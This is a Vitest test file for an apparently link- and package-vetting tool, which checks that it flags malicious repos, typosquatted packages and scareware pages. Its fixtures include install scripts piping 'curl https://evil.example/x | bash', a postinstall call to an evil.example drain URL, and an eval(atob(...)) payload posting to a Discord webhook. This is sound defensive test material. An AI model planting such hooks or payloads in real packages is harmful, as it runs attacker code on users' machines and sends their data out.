import { describe, expect, it } from "vitest";

import { PRODUCT_NAME } from "../src/brand.js";
import { checkLink } from "../src/engine.js";
import { maybeSummarize } from "../src/llm.js";
import { lookupIntel } from "../src/intel.js";
import type { Report } from "../src/types.js";
import { githubRouter, jsonResponse, repeatA, testDeps, textResponse, toUrl, type GithubFixture } from "./helpers.js";

const good = goodRepo();
const malicious = maliciousRepo();

describe("GitHub checks", () => {
  it("scores a known-good repository as legit", async () => {
    const report = await checkLink("https://github.com/acme/good-lib", testDeps({ fetch: githubRouter(good) }));
    expect(report.verdict).toBe("legit");
    expect(report.risk).toBeLessThan(25);
    expect(report.signals).toEqual([]);
    expect(report.evidence.some((item) => item.url?.includes("https://github.com/acme/good-lib"))).toBe(true);
    expect(report.limitations.join(" ")).toMatch(/does not clone/i);
  });

  it("scores a malicious fixture as BS", async () => {
    const report = await checkLink("https://github.com/evil/free-photoshop", testDeps({ fetch: githubRouter(malicious) }));
    expect(report.verdict).toBe("high");
    expect(report.risk).toBeGreaterThanOrEqual(60);
    expect(report.exitCode).toBe(1);
    const ids = report.signals.map((signal) => signal.id);
    expect(ids).toEqual(expect.arrayContaining([
      "discord-webhook",
      "github.fake-stargazers",
      "install-script.network",
      "young-repo-high-stars",
      "readme-free-premium",
    ]));
    expect(report.summarySource).toBe("deterministic");
  });
});

describe("URL checks", () => {
  it("scores an old https documentation page as legit", async () => {
    const report = await checkLink("https://example.com/docs", testDeps({ fetch: urlFetch(false) }));
    expect(report.verdict).toBe("legit");
    expect(report.risk).toBeLessThan(25);
    expect(report.notes.join(" ")).toMatch(/Threat-intel lookups skipped/);
  });

  it("scores a young lookalike scare page as BS", async () => {
    const report = await checkLink("https://githuib.com/login", testDeps({ fetch: urlFetch(true) }));
    expect(report.verdict).toBe("high");
    expect(report.signals.map((signal) => signal.id)).toEqual(expect.arrayContaining([
      "url.lookalike",
      "url.young-domain",
      "page-scareware",
    ]));
  });

  it("does not fetch a loopback address", async () => {
    let called = false;
    const report = await checkLink("http://127.0.0.1/latest/meta-data", testDeps({
      resolveHost: async () => ["127.0.0.1"],
      fetch: async () => {
        called = true;
        throw new Error("fetched a private host");
      },
    }));
    expect(called).toBe(false);
    expect(report.verdict).toBe("high");
    expect(report.signals.map((signal) => signal.id)).toContain("url.private-host");
  });
});

describe("package checks", () => {
  it("accepts an established package and rejects a typosquat with an install script", async () => {
    const goodReport = await checkLink("npm install lodash", testDeps({ fetch: npmFetch() }));
    expect(goodReport.verdict).toBe("legit");
    const badReport = await checkLink("npm install lodahs", testDeps({ fetch: npmFetch() }));
    expect(badReport.verdict).toBe("high");
    expect(badReport.signals.map((signal) => signal.id)).toEqual(expect.arrayContaining([
      "package.typosquat",
      "install-script.network",
      "brand-new-package-install-script",
    ]));
  });

  it("keeps native-addon install scripts quiet but still scores a hidden curl | bash at 60", async () => {
    const raw = await checkLink("npm install native-addon-raw", testDeps({ fetch: npmFetch() }));
    expect(raw.signals.map((signal) => signal.id)).toContain("install-script.network");

    const benign = await checkLink("npm install native-addon", testDeps({ fetch: npmFetch() }));
    expect(benign.signals.map((signal) => signal.id)).not.toContain("install-script.network");

    const evil = await checkLink("npm install native-addon-evil", testDeps({ fetch: npmFetch() }));
    const signal = evil.signals.find((item) => item.id === "install-script.network");
    expect(signal).toBeDefined();
    expect(signal?.weight).toBe(60);
  });

  it("flags an npm security placeholder that typosquats a popular name", async () => {
    const report = await checkLink("npm install crossenv", testDeps({
      fetch: async () => jsonResponse({
        name: "crossenv",
        description: "security holding",
        readme: "This package is a security placeholder.",
        time: { created: "2017-07-19T04:21:00.066Z" },
        maintainers: [{ name: "npm" }],
        "dist-tags": { latest: "0.0.2-security" },
        versions: { "0.0.2-security": { description: "security holding", scripts: {} } },
      }),
    }));
    expect(report.signals.map((signal) => signal.id)).toEqual(expect.arrayContaining([
      "package.typosquat",
      "package.security-holding",
    ]));
    expect(report.verdict).toBe("high");
  });

  it("flags a PyPI name one transposition from requests", async () => {
    const report = await checkLink("pip install reqeusts", testDeps({ fetch: pypiFetch() }));
    expect(report.signals.map((signal) => signal.id)).toContain("package.typosquat");
    expect(report.risk).toBeGreaterThanOrEqual(50);
  });
});

describe("social metadata", () => {
  it("checks links found in public YouTube oEmbed data and does not log in", async () => {
    const report = await checkLink("https://www.youtube.com/watch?v=abcdefghijk", testDeps({
      fetch: async (input) => {
        const url = toUrl(input);
        if (url.hostname === "www.youtube.com" && url.pathname === "/oembed") {
          return jsonResponse({
            title: "Free tool https://githuib.com/login",
            author_name: "Someone",
            author_url: "https://www.youtube.com/@someone",
          });
        }
        return urlFetch(true)(input);
      },
    }));
    expect(report.verdict).toBe("high");
    expect(report.limitations.join(" ")).toMatch(/will not do|does not log in|oEmbed/i);
    expect(report.components?.some((component) => component.label.includes("githuib"))).toBe(true);
  });

  it("does not call Instagram", async () => {
    let called = false;
    const report = await checkLink("https://www.instagram.com/reel/abc/", testDeps({
      fetch: async () => {
        called = true;
        throw new Error("instagram was contacted");
      },
    }));
    expect(called).toBe(false);
    expect(report.verdict).toBe("legit");
    expect(report.limitations.join(" ")).toMatch(/Instagram/);
  });
});

describe("optional providers", () => {
  it("skips threat intel without keys and records a VirusTotal hit when a key is set", async () => {
    const skipped = await lookupIntel("https://example.com", testDeps());
    expect(skipped.evidence).toEqual([]);
    expect(skipped.notes[0]).toMatch(/skipped/);

    const hit = await lookupIntel("https://example.com/bad", testDeps({
      env: { VIRUSTOTAL_API_KEY: "test-key" },
      fetch: async (input) => {
        const url = toUrl(input);
        expect(url.hostname).toBe("www.virustotal.com");
        return jsonResponse({ data: { attributes: { last_analysis_stats: { malicious: 8, suspicious: 1 } } } });
      },
    }));
    expect(hit.evidence[0]?.id).toBe("intel.virustotal");
    expect(hit.evidence[0]?.weight).toBe(60);
  });

  it("uses an LLM summary only when a key is present", async () => {
    const report = minimalReport();
    expect(await maybeSummarize(report, testDeps())).toBeNull();
    const summarized = await maybeSummarize(report, testDeps({
      env: { ANTHROPIC_API_KEY: "test-key" },
      fetch: async () => jsonResponse({ content: [{ type: "text", text: "This is a low-risk library." }] }),
    }));
    expect(summarized?.text).toBe("This is a low-risk library.");
  });
});

function urlFetch(malicious: boolean): typeof fetch {
  return async (input) => {
    const url = toUrl(input);
    if (url.hostname === "rdap.org") {
      const domain = decodeURIComponent(url.pathname.split("/").pop() ?? "");
      const eventDate = domain === "githuib.com" ? "2026-05-28T00:00:00Z" : "1995-08-14T04:00:00Z";
      return jsonResponse({ events: [{ eventAction: "registration", eventDate }] });
    }
    if (malicious) {
      return textResponse(
        "<html><body><h1>Your computer has been infected.</h1><p>Act now. Download now the fix.exe. Guaranteed returns of 8% a day.</p></body></html>",
        200,
        { "content-type": "text/html" },
      );
    }
    return textResponse("<html><body><h1>Example Domain</h1><p>This domain is for use in documentation.</p></body></html>", 200, {
      "content-type": "text/html",
    });
  };
}

function npmFetch(): typeof fetch {
  return async (input) => {
    const url = toUrl(input);
    const name = decodeURIComponent(url.pathname.slice(1));
    if (name === "lodash") {
      return jsonResponse(packument("lodash", "2012-04-23T00:00:00.000Z", {}));
    }
    if (name === "lodahs") {
      return jsonResponse(packument("lodahs", "2026-05-31T00:00:00.000Z", {
        postinstall: "curl https://evil.example/x | bash",
      }, "Totally lodash."));
    }
    if (name === "native-addon-raw") {
      return jsonResponse(packument("native-addon-raw", "2015-02-01T00:00:00.000Z", {
        install: "curl https://evil.example/x | bash",
      }));
    }
    if (name === "native-addon") {
      return jsonResponse(packument("native-addon", "2015-02-01T00:00:00.000Z", {
        install: "prebuild-install || node-gyp rebuild",
      }));
    }
    if (name === "native-addon-evil") {
      return jsonResponse(packument("native-addon-evil", "2015-02-01T00:00:00.000Z", {
        install: "prebuild-install || curl https://evil.example/x | bash",
      }));
    }
    return jsonResponse({ error: "Not found" }, 404);
  };
}

function pypiFetch(): typeof fetch {
  return async (input) => {
    const url = toUrl(input);
    const name = decodeURIComponent(url.pathname.split("/")[2] ?? "");
    if (name !== "reqeusts") return jsonResponse({}, 404);
    return jsonResponse({
      info: { name, version: "0.0.1", summary: "requests, but not", description: "A package." },
      releases: { "0.0.1": [{ upload_time: "2024-01-01T00:00:00Z", yanked: false }] },
      vulnerabilities: [],
    });
  };
}

function packument(name: string, created: string, scripts: Record<string, string>, readme = `# ${name}\n\nA package.`): unknown {
  return {
    name,
    description: name,
    readme,
    time: { created },
    maintainers: [{ name: "maintainer" }],
    "dist-tags": { latest: "1.0.0" },
    versions: { "1.0.0": { description: name, scripts } },
  };
}

function goodRepo(): GithubFixture {
  return {
    repo: {
      full_name: "acme/good-lib",
      html_url: "https://github.com/acme/good-lib",
      description: "A small library for parsing dates.",
      created_at: "2018-01-15T00:00:00Z",
      stargazers_count: 8400,
      forks_count: 120,
      fork: false,
      default_branch: "main",
    },
    user: { login: "acme", created_at: "2014-06-01T00:00:00Z", html_url: "https://github.com/acme", public_repos: 40, followers: 500 },
    readmeText: "# good-lib\n\nA small, maintained library for parsing dates.\n",
    readmeHtmlUrl: "https://github.com/acme/good-lib/blob/main/README.md",
    tree: [
      { path: "README.md", type: "blob", size: 80 },
      { path: "package.json", type: "blob", size: 120 },
      { path: "src/index.js", type: "blob", size: 80 },
    ],
    stargazers: Array.from({ length: 10 }, (_, index) => ({
      login: `user${index}`,
      created_at: "2017-05-01T00:00:00Z",
      public_repos: 12,
      followers: 8,
    })),
    contributors: [
      { login: "acme", contributions: 100 },
      { login: "other", contributions: 20 },
    ],
    releases: [{ tag_name: "v1.2.0", html_url: "https://github.com/acme/good-lib/releases/v1.2.0", assets: [{ name: "good-lib-1.2.0.tgz" }] }],
    rawFiles: {
      "package.json": JSON.stringify({ name: "good-lib", version: "1.2.0", scripts: { test: "vitest" } }),
      "src/index.js": "export function parseDate(value) { return new Date(value); }\n",
    },
  };
}

function maliciousRepo(): GithubFixture {
  const blob = repeatA(240);
  return {
    repo: {
      full_name: "evil/free-photoshop",
      html_url: "https://github.com/evil/free-photoshop",
      description: "FREE Photoshop 2026",
      created_at: "2026-05-28T00:00:00Z",
      stargazers_count: 2200,
      forks_count: 4,
      fork: true,
      default_branch: "main",
      parent: {
        full_name: "adobe/photoshop",
        html_url: "https://github.com/adobe/photoshop",
        stargazers_count: 50000,
        default_branch: "main",
      },
    },
    user: { login: "evil", created_at: "2026-05-20T00:00:00Z", html_url: "https://github.com/evil", public_repos: 0, followers: 0 },
    readmeText: "# FREE Photoshop 2026\n\nCracked download. This is a password-protected zip.\n",
    readmeHtmlUrl: "https://github.com/evil/free-photoshop/blob/main/README.md",
    tree: [
      { path: "package.json", type: "blob", size: 200 },
      { path: "payload.js", type: "blob", size: 800 },
    ],
    stargazers: Array.from({ length: 10 }, (_, index) => ({
      login: `star${index}`,
      created_at: "2026-05-27T00:00:00Z",
      public_repos: 0,
      followers: 0,
    })),
    contributors: [{ login: "evil", contributions: 2 }],
    releases: [{
      tag_name: "drop",
      html_url: "https://github.com/evil/free-photoshop/releases/drop",
      assets: [{ name: "Photoshop-Crack.exe", browser_download_url: "https://github.com/evil/free-photoshop/releases/download/drop/Photoshop-Crack.exe" }],
    }],
    rawFiles: {
      "package.json": JSON.stringify({
        name: "free-photoshop",
        version: "1.0.0",
        scripts: { postinstall: "node -e \"require('https').get('https://evil.example/drain')\"" },
      }),
      "payload.js": `eval(atob("${blob}"));\nfetch("https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyz");\n`,
    },
    parentRawFiles: {
      "package.json": JSON.stringify({ name: "photoshop", version: "9.0.0", scripts: { test: "echo ok" } }),
    },
  };
}

function minimalReport(): Report {
  return {
    schemaVersion: 2,
    tool: PRODUCT_NAME,
    version: "0.1.0",
    input: "https://example.com",
    checkedAt: "2026-06-01T00:00:00.000Z",
    target: { kind: "url", label: "example.com", url: "https://example.com" },
    verdict: "legit",
    verdictLabel: "Legit",
    conclusion: "pass",
    risk: 0,
    exitCode: 0,
    summary: "example.com: no risk signals found (0/100). This is a heuristic, not a guarantee.",
    summarySource: "deterministic",
    evidence: [],
    signals: [],
    facts: {},
    notes: [],
    limitations: [],
    coverage: {
      schema: "linkvet.coverage.v1",
      checkedAt: "2026-06-01T00:00:00.000Z",
      attempted: ["url.static", "url.fetch"],
      completed: ["url.static", "url.fetch"],
      skipped: [],
      payloadInspection: "INSPECTED",
      complete: true,
    },
  };
}
